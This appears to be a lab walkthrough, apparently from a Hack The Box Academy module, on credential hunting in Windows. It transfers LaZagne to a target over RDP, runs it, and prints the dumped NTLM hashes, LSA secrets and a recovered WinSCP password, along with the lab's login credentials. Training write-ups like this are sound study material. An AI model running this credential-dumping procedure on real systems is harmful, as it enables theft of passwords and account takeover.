## Credential Hunting in Windows

1. make a directory for sharing LaZagne.

```
mkdir credential-hunting

cd credential-hunting
```

2. download [Lazagne.exe](https://github.com/AlessandroZ/LaZagne/releases/download/v2.4.7/LaZagne.exe).

```
wget https://github.com/AlessandroZ/LaZagne/releases/download/v2.4.7/LaZagne.exe -O LaZagne.exe
```

3. connect to the target machine with rdp drive redirection.

```
xfreerdp /v:$target_ip /u:Bob /p:HTB_@cademy_stdnt! /drive:transfer,/home/kali/htb/password-attacks/credential-hunting
```

<p align="center">
  <img src="screenshots/credential-hunting-rdp.png" alt="credential-hunting-rdp.png" width="1000">
</p>

4. access the shared directory on windows.

```
PS C:\Windows\system32> cd \\tsclient\transfer
PS Microsoft.PowerShell.Core\FileSystem::\\tsclient\transfer> ls


    Directory: \\tsclient\transfer


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        4/10/2025   7:15 AM       10136093 LaZagne.exe
```

5. move `LaZagne.exe` to desktop.

```
PS Microsoft.PowerShell.Core\FileSystem::\\tsclient\transfer> mv .\LaZagne.exe C:\Users\bob\Desktop\
```

6. run `LaZagne.exe`.

```
PS C:\Users\bob\Desktop> .\LaZagne.exe all
```

output:
```

|====================================================================|
|                                                                    |
|                        The LaZagne Project                         |
|                                                                    |
|                          ! BANG BANG !                             |
|                                                                    |
|====================================================================|

- Date: 2026-11-30 21:03:08
- Username: bob
- Hostname:Laptop01

##################  User: SYSTEM ################## 

------------------- Hashdump -----------------
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:72639bbb94990305b5a015220f8de34e:::
bob:1001:aad3b435b51404eeaad3b435b51404ee:3c0e5d303ec84884ad5c3b7876a06ea6:::


------------------- Lsa_secrets -----------------
DPAPI_SYSTEM
0000   01 00 00 00 C0 3A 4A 9B 2C 04 5E 54 55 43 F3 DC    .....:J.,.^TUC..
0010   B9 C1 81 BB 17 D6 BD CE 50 B9 FA 0F D7 94 52 15    ........P.....R.
0020   01 11 35 73 08 74 8F 7C A1 01 94 4A                ..5s.t.|...J

NL$KM
0000   40 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00    @...............
0010   E4 FE 18 4B 25 46 81 18 BF 23 F5 A3 2A E8 36 97    ...K%F...#..*.6.
0020   6B A4 92 B3 A4 32 DE B3 91 17 46 B8 EC 63 C4 51    k....2....F..c.Q
0030   A7 0C 18 26 E9 14 5A A2 F3 42 1B 98 ED 0C BD 9A    ...&..Z..B......
0040   0C 1A 1B EF AC B3 76 C5 90 FA 7B 56 CA 1B 48 8B    ......v...{V..H.
0050   32 B3 2C 95 2E 46 50 5A 46 F7 6E 53 66 FB DA 53    2.,..FPZF.nSf..S


##################  User: bob ################## 

------------------- Winscp -----------------

Password found !!!
URL: 10.129.202.64
Login: ubuntu
Password: FSadmin123
Port: 22

##################  User: cjohnson ################## 

No passwords found for this user !

##################  User: jmarston ################## 

No passwords found for this user !

##################  User: jstapleton ################## 

No passwords found for this user !


[+] 1 passwords have been found.
```

7. read `password.ods`.

<p align="center">
  <img src="screenshots/password-opendocumentspreadsheet.png" alt="password-opendocumentspreadsheet.png" width="1000">
</p>

8. read `GitlabAccessCodeJustIncase.txt`.

<p align="center">
  <img src="screenshots/gitlabaccesscodejustincase.png" alt="gitlabaccesscodejustincase.png" width="1000">
</p>

9. read `BulkaddADusers.ps1`.

<p align="center">
  <img src="screenshots/bulkaddadusers.png" alt="bulkaddadusers.png" width="1000">
</p>

10. read `EdgeRouterConfigs`.

<p align="center">
  <img src="screenshots/edgerouterconfigs.png" alt="edgerouterconfigs.png" width="1000">
</p>